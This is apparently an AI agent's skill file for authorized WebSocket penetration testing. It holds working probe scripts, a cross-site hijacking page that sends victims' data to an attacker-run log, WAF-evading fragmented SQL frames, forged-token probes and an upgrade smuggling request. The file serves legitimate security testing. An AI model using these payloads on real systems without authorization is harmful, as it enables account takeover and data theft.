---
name: websocket-security
category: vulnerabilities
description: Executable WebSocket procedure - handshake and Origin matrix, CSWSH proof, subprotocol and first-message auth, channel authorization, message injection, frame handling, upgrade smuggling boundary, decision tree, validation, false positives, chain-to-impact, evidence bar and platform handoff.
depends_on: []
---

# WebSocket Security

A WebSocket is an HTTP Upgrade that stops being HTTP. The handshake is an ordinary request, so the
browser attaches cookies to it; the connection after `101 Switching Protocols` is not covered by the
same-origin policy, so a page on any origin can attempt the handshake and, if the server accepts it,
speak the protocol with the victim's ambient credentials. Authentication is ad hoc: a cookie, a
subprotocol token, a first message, a query parameter, or nothing. Authorization is often checked at
connect and never again.

The class reduces to three legs, and every test measures one:

1. **An authentication model.** Something identifies the socket: cookie, `Sec-WebSocket-Protocol`
   token, first-message token, query string, mTLS, or nothing.
2. **A cross-origin path.** The server accepts a handshake whose `Origin` is not its own, or accepts
   no `Origin` at all, and the browser sends the victim's cookies with it.
3. **An authorization gap on a message, channel or event.** The socket can read data or perform
   actions belonging to another principal, another role, or a privilege the UI never exposes.

Remove leg one and the socket is anonymous: usually not a finding by itself. Remove leg two and the
class is an API authorization problem: still testable with two accounts, just not cross-site. Remove
leg three and you have a socket that echoes your own data: a curiosity. The finding is a message type
or channel that returns someone else's data or performs an action the caller should not be able to.

## Ownership boundary

| Question | Owner |
|---|---|
| REST/GraphQL conventions, schema, versioning, batch abuse | `api-security` |
| The principal-per-endpoint matrix, roles, object ownership sweeps | `auth-matrix-systematic` |
| Upgrade framing, CL/TE desync, pause-based and H2 downgrade smuggling | `http-request-smuggling` |
| Server-sent events as a protocol with its own parser | `sse` |
| CORS misconfiguration on ordinary HTTP responses | `cors-misconfiguration` |
| GraphQL subscription payload semantics, resolver authorization | `graphql`, `graphql-attacks` |
| Discovery of socket URLs and message shapes inside bundles | `js-analysis` |
| Window messaging and postMessage trust | `postmessage-security` |
| Recovering an unknown socket protocol from an app or binary | `client-protocol-reversing` |

- `http-request-smuggling` owns the Upgrade-framing desync: whether a front end and backend disagree
  about where the upgrade request ends. This file only uses the handshake as a detection signal and
  follows that file's stop rules.
- `sse` owns `text/event-stream`. The CSWSH principle transfers, but SSE has no Upgrade and no
  client-to-server frames, so its procedure is theirs.
- `auth-matrix-systematic` owns the full matrix. This file owns the socket-specific cells: channel
  names, subscription topics, per-event authorization and connection-lifetime auth.
- `graphql` owns subscription payload semantics; this file owns the handshake, Origin and cross-site
  read of a subscription socket.

## Mechanism table

| Mechanism | The assumption that breaks | What you can see | First test |
|---|---|---|---|
| Cookie-auth socket without Origin check | Same-origin policy protects the connection | Your page's handshake gets `101` with the victim's cookies | Test 2 |
| Origin allowlist with a parser flaw | String equality on a prefix is equality | `evil.target.com`, `target.com.evil.com`, `null`, case variants accepted | Test 1 |
| Subprotocol as auth | The protocol list is not a credential channel | A malformed or tokenless protocol still gets `101` | Test 3 |
| First-message auth | Nothing is processed before authentication | A data request answered before any auth message | Test 3 |
| Channel name from the client | Subscribing is not authorization | Another user's channel, admin channel, wildcard topic delivers events | Test 4 |
| Message fields never re-validated | The UI is the schema | A field the UI never sends changes the action's principal or target | Test 5 |
| Frame type not enforced | Text and binary frames reach the same handler safely | Binary frame bypasses a text filter, or crashes the handler | Test 6 |
| Auth checked at connect only | A socket inherits nothing after the check | A revoked token, downgraded role or removed membership keeps receiving | Test 7 |
| Upgrade treated as a normal request | The proxy knows where the upgrade body ends | Smuggled bytes after the handshake take effect | Test 8 |
| Two delivery paths | Both paths sanitize independently | WS broadcast carries fields the REST GET strips | Test 7 |

Every row is decided by a probe. Version matrices explain a failed probe and choose the next variant;
they never write off a socket.

## Discovery signals

| Signal | Where to check | What it means |
|---|---|---|
| `42["event",{...}]` frame prefix | DevTools WS tab | Socket.IO v4; namespace auth often missing |
| `{"t":"d","d":{...}}` frame format | DevTools WS tab | Firebase Realtime DB; rules may over-share subtrees (Instacart case) |
| `/sockjs/` or `/sockjs/info` path | Network tab, JS bundles | SockJS or Meteor DDP; classic CSWSH target, Origin rarely checked (Legal Robot case) |
| `/cable` plus `{"type":"subscribe"}` | Network tab | ActionCable (Rails); channel auth separate from connection auth |
| `/hubs/` or `negotiate?negotiateVersion=` | Network tab | SignalR (.NET); hub method invocation may skip per-method auth |
| `Sec-WebSocket-Protocol: graphql-transport-ws` | Upgrade headers | GraphQL subscriptions; per-subscription auth often absent (Shopify case) |
| `/ws` or `/websocket` plus `{"event":...}` | Network tab | Pusher or Ably; channel auth callbacks may be bypassable |
| `wss://*/phoenix/websocket` | Network tab | Phoenix Channels; topic auth versus socket auth gap |
| `Connection: Upgrade` plus `101 Switching` | Proxy history | Raw WS; test every header: Origin, Cookie, protocol |
| `text/event-stream` Content-Type | Response headers | SSE; same cross-site principle, own skill |
| gRPC-Web streaming frames | Binary WS frames | Metadata tokens may not propagate to stream RPCs |

## When this applies

`ws://` or `wss://` for chat, games, trading, notifications, collaborative editing; dashboards and
monitoring UIs; mobile apps using sockets (intercept with a proxy plus Frida); anything accepting
`Connection: Upgrade`.

## Probe harness

Zero dependencies for the handshake, so it works on any host. The second harness needs the
`websockets` package.

```python
# /tmp/ws/hs.py <host> <path> <origin|none> [cookie]
# Sends one handshake and prints the status line, the upgrade headers and the body if it is not 101.
import socket, ssl, sys, os, base64

HOST, PATH, ORIGIN = sys.argv[1], sys.argv[2], sys.argv[3]
COOKIE = sys.argv[4] if len(sys.argv) > 4 else ""
key = base64.b64encode(os.urandom(16)).decode()
lines = ["GET %s HTTP/1.1" % PATH, "Host: %s" % HOST, "Upgrade: websocket",
         "Connection: Upgrade", "Sec-WebSocket-Version: 13",
         "Sec-WebSocket-Key: %s" % key, "User-Agent: %s" % os.environ.get("UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36")]
if ORIGIN != "none":
    lines.append("Origin: %s" % ORIGIN)
if COOKIE:
    lines.append("Cookie: %s" % COOKIE)
req = ("\r\n".join(lines) + "\r\n\r\n").encode()

s = socket.create_connection((HOST, 443), timeout=10)
s = ssl.create_default_context().wrap_socket(s, server_hostname=HOST)
s.sendall(req)
data = b""
while b"\r\n\r\n" not in data:
    chunk = s.recv(4096)
    if not chunk:
        break
    data += chunk
head, _, body = data.partition(b"\r\n\r\n")
print(head.decode("latin-1"))
print("--- body (first 400 bytes, only meaningful when not 101) ---")
print(body[:400].decode("latin-1", "replace"))
s.close()
```

```bash
# The same handshake with curl; --http1.1 keeps h2 from hiding the Upgrade.
curl -sS -i --http1.1 --max-time 5 \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Origin: https://obs-ws.attacker.test' \
  "https://target.example/ws" | head -20

# websocat for interactive work.
pipx install websocat 2>/dev/null || cargo install websocat
echo '{"action":"probe"}' | websocat --header 'Origin: https://obs-ws.attacker.test' wss://target.example/ws
websocat -v wss://target.example/ws
```

```python
# /tmp/ws/msg.py <url> <origin|none> <cookie|-> <json>: send one frame, print every reply for 5s.
import asyncio, json, ssl, sys
import websockets

URL, ORIGIN, COOKIE, PAYLOAD = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
HEADERS = {}
if COOKIE != "-":
    HEADERS["Cookie"] = COOKIE

async def main():
    kw = {"ssl": ssl.create_default_context(), "additional_headers": HEADERS}
    if ORIGIN != "none":
        kw["origin"] = ORIGIN
    async with websockets.connect(URL, **kw) as ws:
        await ws.send(PAYLOAD)
        await asyncio.sleep(5)
        try:
            while True:
                print(await asyncio.wait_for(ws.recv(), timeout=1))
        except (asyncio.TimeoutError, websockets.ConnectionClosed):
            pass

asyncio.run(main())
```

If the platform proxy does not record frames, keep the handshake from `hs.py` as your traffic proof
and paste frame text into the evidence field. A `101` is not impact until a frame returns data.

## Test 1: Handshake inventory and Origin matrix

Find every socket, then learn which origins the server accepts. One variable per probe: same path,
same cookie, only `Origin` changes.

```bash
# Find socket URLs in bundles, and hook the constructor in a live page's console.
grep -rhoE '"(ws{1,2}://|wss?://)[^"]+"' js_dump/*.js | sort -u
# const W = window.WebSocket; window.WebSocket = function (u, ...a) { console.log("WS", u); return new W(u, ...a); };
# In Burp: Proxy > WebSockets history > Repeat. Caido has a WS intercept.
```

```bash
for o in none https://target.example https://evil.target.example \
         https://target.example.evil.test https://TARGET.EXAMPLE null; do
  printf '%-38s ' "$o"
  python3 /tmp/ws/hs.py target.example /ws "$o" 2>/dev/null \
    | head -1
done
```

Acceptance matrix to record:

| Origin sent | `101` | Reading |
|---|---|---|
| `https://target.example` | yes | Baseline works; you have a live socket |
| omitted (`none`) | yes | Server skips the check when the header is absent; browsers always send it, so this alone is not a cross-site bug, but it signals weak validation |
| `null` | yes | Sandboxed iframe or `data:` page can reach it, which makes the CSWSH page trivial |
| `https://evil.target.example` | yes | Unanchored suffix check; any subdomain, including a taken-over one, works |
| `https://target.example.evil.test` | yes | Unanchored prefix check |
| `https://TARGET.EXAMPLE`, trailing dot, IDN homoglyph | yes | String comparison instead of a normalized comparison |

More origin shapes once the simple ones pass: `http://target.example` (scheme downgrade),
`https://target.example:443` (port kept), `https://target.example@evil.test` (userinfo), and a
homoglyph of the target name.

A `101` with an attacker origin is Test 2's precondition, not the finding.

## Test 2: Cross-Site WebSocket Hijacking

CSWSH needs all three: cookie-based auth, no usable Origin validation, no per-connection token. The
proof is a page on another origin that reads data or performs an action as the victim.

```html
<!-- /tmp/ws/poc.html: serve from your host, open in a browser where the victim is logged in. -->
<script>
const log = (m) => fetch("/log?d=" + encodeURIComponent(m));   // same attacker origin, so no CORS
const ws = new WebSocket("wss://target.example/ws");
ws.onopen = () => {
  ws.send('{"action":"get_profile"}');          // read as the victim
  ws.send('{"action":"get_messages","limit":5}');
};
ws.onmessage = (e) => log(e.data.slice(0, 2000));
</script>
```

Serve it and read the exfil from the server's own access log:

```bash
python3 -m http.server 8000 --directory /tmp/ws   # visit http://<your-ip>:8000/poc.html
# every "GET /?d=..." line in its log is evidence the victim's socket returned data
```

Variants that decide whether the class applies, in the order to test:

1. Cookie auth and Origin ignored: the PoC above is the whole finding.
2. Token in the first message: the cross-site page cannot know the token, so plain CSWSH fails; test
   whether messages are processed before the auth message (Test 3).
3. No cookies, token in a URL query: if the token is guessable or leaks, the cross-site read returns.
4. Browser differences: `SameSite=Strict` cookies are not sent on the cross-site handshake; Firefox
   Total Cookie Protection and Chrome Private Network Access can block a private-address target. State
   the browser you proved it in.
5. `window.open` variant: a top-level navigation carries `SameSite=Lax` cookies where an iframe would
   not; open the target, keep the opener, then connect from a page the opener controls.

Impact requires reading a response, not just sending: a socket that returns the victim's data to your
frame is the finding; one that only accepts a write is a CSRF-equivalent action.

## Test 3: Subprotocol and first-message authentication

When auth rides in `Sec-WebSocket-Protocol` or the first frame, the handshake and the pre-auth window
are where to test.

```bash
# Subprotocol shapes: drop the token, duplicate it, use a wrong one, inject a delimiter.
for p in 'graphql-transport-ws' 'graphql-transport-ws, eyJhbGciOiJub25lIn0.' \
         'token' '' 'graphql-transport-ws, admin'; do
  printf '%-48s ' "$p"
  python3 /tmp/ws/hs.py target.example /ws https://target.example \
    | head -1
done
```

```python
# Send data before auth, then auth with a bad token, then data again.
# /tmp/ws/preauth.py <url> <cookie>
import asyncio, ssl, sys
import websockets

URL, COOKIE = sys.argv[1], sys.argv[2]

async def main():
    async with websockets.connect(URL, origin="https://target.example",
                                  additional_headers={"Cookie": COOKIE},
                                  ssl=ssl.create_default_context()) as ws:
        for frame in ['{"action":"get_users"}', '{"action":"get_profile"}',
                      '{"auth":"invalid"}', '{"action":"get_messages"}']:
            await ws.send(frame)
            try:
                print(frame, "->", await asyncio.wait_for(ws.recv(), timeout=2))
            except asyncio.TimeoutError:
                print(frame, "-> no reply")

asyncio.run(main())
```

| Behaviour | Reading |
|---|---|
| Data frames answered before any auth message | Pre-auth action; the first-message model is broken |
| Auth failure does not close the socket and data still flows | Rejection is cosmetic |
| Token echoed in an error frame | Token disclosure to a lower-privileged peer |
| Malformed token accepted (truncated, wrong case, `alg:none` JWT) | Parser tolerance; test the token as an input |
| Expired token accepted, or a short token issued without a signature | No expiry check; handshakes are rarely rate limited, so bruteforce is viable |
| Connection stays open indefinitely with no auth | No connect-to-auth timeout; resource abuse, usually informational |

Also try the degenerate values in the protocol list: empty, uppercase, a duplicate protocol, and a
valid token for a different environment or tenant. A parser that picks the first entry while the auth
check reads the last is a bypass.

## Test 4: Channel and topic authorization

Subscribe to names you should not be able to reach. This is the highest-yield test on a socket: one
frame, one data set.

```bash
python3 /tmp/ws/msg.py wss://target.example/ws https://target.example "$COOKIE" \
  '{"action":"subscribe","channel":"user:OTHER_USER_ID"}'
python3 /tmp/ws/msg.py wss://target.example/ws https://target.example "$COOKIE" \
  '{"action":"subscribe","channel":"admin"}'
python3 /tmp/ws/msg.py wss://target.example/ws https://target.example "$COOKIE" \
  '{"action":"subscribe","channel":"*"}'
```

Enumerate in this order: a numeric or UUID neighbour of your own channel (`user:{your_id+1}`), the admin
and debug names (`admin`, `debug`, `internal`, `system`, `monitor`), a wildcard (`*`, `#`, `org:*`), a
parent topic (`org:*` instead of `org:myteam`), presence channels of rooms you are not in, and a private
channel with a forged `auth` field.

| Pattern | Test | What leaks | Severity |
|---|---|---|---|
| `user:{id}` | Subscribe to another id | Messages, notifications, account events | High |
| Wildcard | `subscribe:*` or `#` | Every channel on the broker | Critical |
| Sequential names | Enumerate `channel_1` to `channel_N` | Existence oracle, then data | Medium |
| Presence channel | Join without membership | User list, online state, metadata | Medium |
| Private auth callback | Forge `{channel}:{socket_id}` HMAC | Private channels without server callback | High |
| GraphQL subscription introspection | `__schema { subscriptionType { fields { name } } }` | Hidden subscription fields (Shopify case) | Medium |
| Nested topic traversal | `org:*` instead of `org:myteam` | Cross-team data in one org | High |
| Admin and debug channels | `admin`, `debug`, `internal`, `system`, `monitor` | Metrics, logs, user activity (Nextcloud case) | High |

On the platform, two accounts from `obsidra_test_account` give the neighbouring id and the victim
identity; the full principal matrix is `auth-matrix-systematic`.

## Test 5: Message injection and mass assignment

Once connected, messages are usually validated less than HTTP: the UI is treated as the schema.

```bash
# Baseline, one added field, one type change, one duplicate key.
echo '{"action":"delete_message","id":123}' > /tmp/ws/base.json
echo '{"action":"delete_message","id":OTHER_ID,"as_user":"admin"}' > /tmp/ws/mass.json
echo '{"action":"get_user","id":[1,2,3]}' > /tmp/ws/type.json
echo '{"action":"update_self","role":"user","role":"admin"}' > /tmp/ws/dup.json
for f in base mass type dup; do
  python3 /tmp/ws/msg.py wss://target.example/ws https://target.example "$COOKIE" \
    "$(cat /tmp/ws/$f.json)"
done
```

The wire formats and their injection points:

| Framework | Wire format | Injection point | Technique | Impact |
|---|---|---|---|---|
| Socket.IO v4 | `42["event",{payload}]` | Event name | `42["admin_broadcast",{...}]` | Trigger handlers the UI never calls |
| SignalR (.NET) | `{"type":1,"target":"Method","arguments":[]}` | `target` | Invoke another hub method by name | Restricted hub methods |
| ActionCable (Rails) | `{"command":"subscribe","identifier":"{\"channel\":\"X\"}"}` | Channel in `identifier` | Subscribe to `AdminChannel`, `DebugChannel` | Admin broadcasts |
| Phoenix Channels | `[null,"N","topic:subtopic","phx_join",{}]` | Topic | Join `admin:lobby`, `user:OTHER_ID` | Cross-user and admin data |
| GraphQL-WS | `{"type":"subscribe","payload":{"query":"subscription {...}"}}` | Query | Introspect, then subscribe to hidden fields | Per-subscription auth bypass |
| Meteor DDP | `{"msg":"method","method":"X","params":[]}` | Method and params | Call undocumented methods | RPC as the victim via CSWSH |
| Firebase RTDB | `{"t":"d","d":{"r":N,"a":"p","b":{"p":"/path"}}}` | Path | Subscribe to `/users`, `/admin` | Whole DB subtrees |
| Raw JSON | `{"action":"X","data":{}}` | Any field | Add `role`, `user_id`, `is_admin` | Privilege escalation, IDOR |
| Pusher/Ably | `{"event":"pusher:subscribe","data":{"channel":"private-X"}}` | Channel | `private-admin`, other users' channels | Unauthorized channels |
| gRPC-Web | Binary protobuf frames | Field numbers | Change values, add field numbers | Validation bypass |

Extra fields to try per message type: the fields the UI never sends (owner ids, role, tenant,
`includeAll=true`, `includeSuspended=true`, `expand=full`); type confusion (int to array, object to
string); missing required fields; duplicated keys where the parser is last-wins; and a value valid for
another user. Server-side field masks are often a UI projection, not an authorization check.

## Test 6: Frame-level handling

Text (opcode `0x1`) and binary (`0x2`) frames reach the same handler in most frameworks; some filter
only one.

```python
# /tmp/ws/frame.py <host> <path> <cookie>: fragmented text, binary payload, oversized frame.
import socket, ssl, sys, os, base64

HOST, PATH, COOKIE = sys.argv[1], sys.argv[2], sys.argv[3]

def frame(opcode, payload, fin=True):
    b = bytearray([(0x80 if fin else 0) | opcode])
    n, mask = len(payload), os.urandom(4)
    if n < 126:
        b.append(0x80 | n)
    elif n < 65536:
        b.append(0x80 | 126); b += n.to_bytes(2, "big")
    else:
        b.append(0x80 | 127); b += n.to_bytes(8, "big")
    b += mask
    b += bytes(c ^ mask[i % 4] for i, c in enumerate(payload))
    return bytes(b)

key = base64.b64encode(os.urandom(16)).decode()
hs = ("GET %s HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
      "Sec-WebSocket-Version: 13\r\nSec-WebSocket-Key: %s\r\nCookie: %s\r\n\r\n"
      % (PATH, HOST, key, COOKIE)).encode()
s = socket.create_connection((HOST, 443), timeout=10)
s = ssl.create_default_context().wrap_socket(s, server_hostname=HOST)
s.sendall(hs)
print(s.recv(4096).decode("latin-1").split("\r\n")[0])

q = b'{"q":"SEL'
s.sendall(frame(0x1, q, fin=False))          # a filter scanning per frame sees no SELECT
s.sendall(frame(0x0, b'ECT * FROM users"}', fin=True))
s.sendall(frame(0x2, b'{"q":"SELECT 1"}'))   # text filter may not inspect binary at all
s.sendall(frame(0x1, b"A" * 200000))         # size limit probe
s.close()
```

What to look for: a crash or stack trace (info disclosure and a lead for memory bugs); a text filter that
a binary frame passes; reassembly after fragmentation that skips per-frame checks; a downstream NUL-byte
truncation; and an advertised-length versus actual-length mismatch producing an out-of-bounds read (the
Apache mod_lua case). Never send a memory-disclosure payload at a shared production endpoint more than
once; a crash is the finding, not a foothold.

## Test 7: Authentication lifecycle

A socket is a cache of the authorization decision made at connect time. Re-test it after the fact.

| Test | Steps | Reading |
|---|---|---|
| Token revocation | Connect, revoke the token or password, wait | Socket still receives data after revocation |
| Session rotation | Change password; reconnect with the old token | Reconnect succeeds or lands unauthenticated but subscribed |
| Handshake race | Send authenticated frames before `connection_init` is processed | Auth is queued, or frames are processed in arrival order |
| Connection multiplexing | Socket.IO namespaces, SignalR hub groups | Auth on the first namespace, not on later joins |
| Role downgrade | Subscribe as admin, then remove the role | Subscription keeps delivering privileged events |
| Dual-path sanitization | Create content with injected metadata via REST, compare REST GET with WS broadcast | WS carries fields REST strips (Mattermost case) |

```bash
# Create with a marker field, then read the REST view and the broadcast view of the same object.
curl -sS -X POST "https://target.example/api/messages" -H "Cookie: $COOKIE" \
  -H 'Content-Type: application/json' \
  -d '{"text":"obs-ws-marker","metadata":{"user_id":"admin","html":"<b>obs-ws</b>"}}'
curl -sS "https://target.example/api/messages/last" -H "Cookie: $COOKIE" | head -c 600
python3 /tmp/ws/msg.py wss://target.example/ws https://target.example "$COOKIE" \
  '{"action":"get_messages","limit":1}'
```

Any field in the WS broadcast but absent from the REST representation is a sanitization gap on the
socket side, which is how a message body becomes stored XSS for every connected client.

## Test 8: Upgrade smuggling and cross-channel auth bleed

Two boundaries: the upgrade request may be a smuggling primitive on some proxies, and a session may
bleed between HTTP and WS.

```bash
# Detection only: does the endpoint accept an upgrade with a body, and does the body affect routing?
curl -sS -i --http1.1 --max-time 5 \
  -H 'Connection: Upgrade, Content-Length: 5' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  --data-binary $'XGET /admin HTTP/1.1\r\nHost: target.example\r\nX:' \
  "https://target.example/ws" | head -20
```

The raw wire shape, for a socket you write yourself:

```
POST /ws HTTP/1.1
Host: target.example
Upgrade: websocket
Connection: Upgrade
Content-Length: 5

XGET /
```

A differential here is a smuggling lead: stop and switch to `http-request-smuggling`, whose stop rules
apply to any desynced shared connection. Do not pipeline follow-up requests on a possibly poisoned
connection.

Cross-channel auth bleed: authenticate on the socket and immediately issue HTTP requests through the
same client. If the HTTP request is attributed to the socket identity, or a handshake adopts the last
HTTP session on the connection, test it with two accounts.

## Defense-bypass pairs

| Defense | Bypass | How to test |
|---|---|---|
| Origin allowlist | `null` origin via a sandboxed iframe: `<iframe sandbox="allow-scripts" src="data:text/html,...">` | Serve the CSWSH PoC from a sandboxed iframe and see whether `null` is accepted |
| Per-connection CSRF token | Token leaked in the bundle, an error frame, or the socket URL | Grep JS for token generation; read error frames for token echo |
| Cookie auth on Upgrade | `SameSite=Lax` allows a top-level navigation; use `window.open` | Open the target in a new window, then connect from the opener |
| Rate limit on HTTP only | Move the same action to the socket | Replay it over WS; no limit means a bypass |
| WAF or IDS on HTTP payloads | Fragmentation splits the payload across frames | Split the injection across two or more frames; the reassembled message reaches the handler |
| Text-frame filter | Send the same payload as a binary frame | `frame.py` with opcode `0x2` |
| Auth at connect, not per message | Change role mid-session | Existing socket keeps receiving privileged events |
| Server-side field mask | Undocumented boolean flags | Add `includeAll=true`, `includeSuspended=true`, `expand=full` to messages |

## Decision tree

```
Start: an endpoint answers 101 (or a client library opens a socket).
|
+- Does the handshake accept an Origin that is not the target's?
|   +- No -> Origin is validated. Test 3 (subprotocol), Test 4 (channels), Test 5 (messages).
|   +- Yes -> is auth cookie-based?
|       +- Yes -> Test 2: cross-site page, read a frame. Two-way access is the finding.
|       +- No, token in first message -> Test 3: pre-auth frames. No pre-auth action -> CSWSH fails.
|       +- No, token in query or subprotocol -> can the token be obtained cross-site? If not, record.
|
+- Does any frame return data for another principal?
|   +- Test 4 channels first (one frame, highest yield), then Test 5 injected fields.
|   +- Cross-user data -> high. Admin data -> critical. Existence oracle only -> medium.
|
+- Does the socket act with more privilege than the caller has?
|   +- Test 5 mass assignment, then Test 7 role downgrade.
|
+- Does the connection outlive the authorization decision?
|   +- Test 7 revocation, rotation and downgrade. Still receiving -> finding.
|
+- Two delivery paths for one object?
|   +- Test 7 dual-path: compare REST GET with the WS broadcast. Fields in WS but not REST -> stored
|      XSS or data leak on the broadcast path.
|
+- Upgrade request with a body behaves oddly?
|   +- Stop. Hand to http-request-smuggling; do not pipeline on that connection.
|
+- Nothing on any branch?
   Record negatives per frame type tested, with the wire format, and move on.
```

## Validation

1. The handshake is recorded with the exact headers sent and the response status line: `101` plus the
   headers the server sent, or a rejection code with its body.
2. The Origin result is per-origin and per-browser: which origin was accepted, in which browser, with
   which cookie attributes.
3. The message or channel is named, with the exact frame sent and the exact frame received.
4. The data returned belongs to a different principal or privilege level, and the control (your own id,
   your own channel) shows the difference.
5. The auth model is stated: cookie, subprotocol, first message, query, or none, and where the check
   happens.
6. For lifecycle claims, the before and after frames are both recorded, with the action that changed
   the authorization state.

## False positives

- The socket requires an Origin-validated handshake and rejects every variant: CSWSH does not apply;
  record the matrix as the negative.
- Auth is a token in the first message and the server refuses all data frames before it: no CSWSH, no
  pre-auth action.
- The channel you subscribed to is a public broadcast channel by design: read the docs and the
  privacy policy before calling it a leak.
- Your own data echoed back because your session is the one subscribed: re-test with a second account.
- A `101` with a non-target Origin but every frame refuses you: the handshake check is missing, the
  data authorization is not; informational unless another leg lands.
- A crash you caused with an oversized frame on a shared endpoint: report the crash with the request,
  not as a data leak, and do not repeat it.
- A token in the URL is a leak only if it is a live credential for this environment.
- Browser differences cut both ways: a Firefox or Chrome mitigation blocking your PoC does not mean the
  other browser is safe; state the browser and the result.

## Chain to impact

| Chain | What it needs | Impact |
|---|---|---|
| CSWSH then data theft | Cookie auth, Origin ignored, a read frame | Full account data exfiltration |
| WS broadcast then IDOR | Foreign ids or object ids in frames, REST endpoints that accept them | Horizontal privilege escalation |
| WS injection then stored XSS | A field the server broadcasts verbatim to other clients | Mass client-side compromise |
| WS message then SSRF | A message parameter the server fetches (link preview, image) | Cloud metadata or internal network access |
| Pre-auth WS then account enumeration | Login or reset over the socket with distinct errors | Enumeration at scale with no rate limit |
| Event leak then takeover | Reset tokens or session ids in a low-priv subscription | Account takeover |
| SPA route bypass then WS leak | A protected view that opens a socket without a validated session | Unauthenticated real-time data |
| Dual-path gap then phishing | Spoofed `user_id` in a broadcast | Fake system message inside the trusted platform |

The chain table is the impact section: the impact is whichever row you can finish, and a row without
its needs met is not a finding.

## Evidence bar

| Claim | Minimum evidence | Reject when |
|---|---|---|
| Origin is not validated | Handshake request with attacker Origin and the `101` response, plus the accepted matrix | A `101` with a non-target origin but no frame exchanged |
| CSWSH reads data | Cross-origin page, victim cookie, received frame with victim data in the access log | Your own session, or a frame that only acknowledges |
| CSWSH performs an action | The action's effect visible in a second, clean session | Only the client's optimistic UI changed |
| Channel authorization gap | Subscribe frame plus received privileged frame, with the wrong-principal id | Public channel, or an error frame |
| Message injection | Baseline frame plus injected frame and the different response or state change | Server rejects the extra field, or the UI-only field is ignored |
| Pre-auth action | Data frame before the auth frame, with the response body | Server queues everything until auth and then rejects |
| Lifecycle gap | Frame received after revocation or downgrade, with timestamps | Reconnect required, and the reconnect fails |
| Dual-path gap | Same object via REST and via broadcast, fields differ | REST also contains the field |
| Frame handling | The crash or bypass with the exact frame bytes and the marker | A generic 500 with no attributable frame |

## Platform execution path

1. `chain-building` with `vulnclass="websocket"` for the chain skeleton (map handshake, prove hijack
   or authorization gap, pivot on message confusion); pass `text` when the class name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the socket host is in
   scope; `action="detail"` when the class or host is capped.
3. `traffic_search` with `host` and `contains` (`ws`, `socket`, `cable`, `hubs`, `graphql`) or
   `body_contains` (`Sec-WebSocket-Key`, `Sec-WebSocket-Protocol`, the frame marker) for a captured
   handshake; `traffic_get` with `id`; `traffic_blob` with `hash` for large frames. The proxy records
   handshakes as requests, so search before opening a new socket.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url` (no requests), then
   `action="register"` with `max_accounts=2` for victim and attacker identities; `action="lease"` with
   `owner` and `slots`; `action="list"` `reveal=true` only when replaying a session cookie;
   `action="delete"` at the end. The second identity turns an echo into an authorization gap.
5. `browser_session` `action="open"` for a clean profile, `action="navigate"` to the in-scope app to
   establish the victim session, `action="checkpoint"` and `action="screenshot"` for the authenticated
   state, `action="har"` for an external capture, `action="close"` at the end. If the cross-origin PoC
   page lives on your listener and the asset gate refuses it, run it outside the managed profile and
   keep the handshake as the in-scope evidence.
6. `oob_create` only when a socket message makes the server fetch: read `configured`, embed `url` or
   the token host, then `oob_hits` with `token`, `after_id` and `wait_seconds`; quote `remote_addr`,
   `user_agent` and the path.
7. `record_fact` once per socket: `summary` the verdict, `detail` the wire format, auth model, accepted
   Origin, channel and frame pair, `evidence` one line, `confidence` `observed` or `inferred`;
   negatives as `observed` only when the matrix was exhaustive.
8. `report_finding` with `vulnclass="websocket"`, `name` within 96 characters (variant plus endpoint,
   for example CSWSH on the notifications socket), `severity`, `summary`, `evidence` (handshake, frame
   pair, access log), `description` root cause (missing Origin check, missing per-channel authorization,
   auth only at connect), `impact` whose data or which action, `remediation` (exact Origin allowlist,
   authorize every subscribe and every message), `asset_ids`, `intent_id`, `traffic_refs` roles
   `baseline`/`proof`/`verification`.
9. `bind_finding_traffic` with the standalone `finding_id` and verified refs; the cross-origin page and
   access log are text evidence, not traffic, so state them in `evidence`. Then `get_finding_traffic` and
   `update_finding_report` with the `evidence_version` you read; `list_findings` first, since sockets and
   their REST twins duplicate. `honeypot_check` before frame fuzzing; `prove_goal` or `goal_met` only
   when another principal's data or an actionable write is demonstrated.

## SSE and the other transports

SSE is one-way over HTTP and has its own skill (`sse`), but the cross-site principle transfers:
`EventSource` sends cookies cross-origin, origin-less requests are accepted by some servers, and a
long-lived connection replays credentials. `Content-Type: text/event-stream`, no Upgrade, no binary
frames and no client-to-server messages, so the channel and message tests here do not apply. For SSE,
run the equivalent of Test 1 and Test 2 and then follow `sse`.

Other transports that reuse this procedure: Socket.IO fallbacks (long-polling still carries cookies and
Origin), SockJS ("xhr_streaming"), gRPC-Web over WS (binary frames, metadata propagation), and agent or
MCP sockets (tool-call messages behave like hub methods; the authorization question is the same, the
impact is a tool invocation).

## Corpus basis

| Id | What it establishes here |
|---|---|
| `vendor-024` | The handshake is not covered by the same-origin policy; Origin validation and in-protocol auth decide exploitability; browser mitigations narrow the class per browser and Node `ws` does not validate Origin by default. Basis of Test 1, Test 2 and the per-browser validation rule. |
| `vendor-013` | An authorization predicate reading a shadow copy while the source of truth differs. The socket holds the connect-time decision as that shadow copy; basis of Test 7's revocation and role-downgrade rows. |
| `synack-057` | A structural validator checked shape and never sub-syntax, and the render-to-someone-else surface was the impact. Basis of Test 5: the schema checks types, the broadcast path leaks fields, and the third-party render is what matters. |
| `synack-017` | Degenerate values skip checks rather than fail them, and a 302 with a small body still carries data. Basis of the malformed-token and pre-auth probe: try `null`, empty and truncated before brute force. |
| `vendor-004` | Parser and semantic ambiguity dominates and a class judged unexploitable without a test was wrong. Basis of Test 6: the same bytes in two frame types are two parser inputs. |
| `vendor-005` | Channel-first test design: enumerate every observable before declaring a bug unexploitable. Basis of the evidence bar and of recording frame-level negatives. |
| `vendor-011` | A sibling subdomain can set a parent-domain cookie with a narrower path and win server precedence. Basis of cross-channel auth bleed, with SameSite no defence because sibling subdomains are same-site. |

## Pro tips

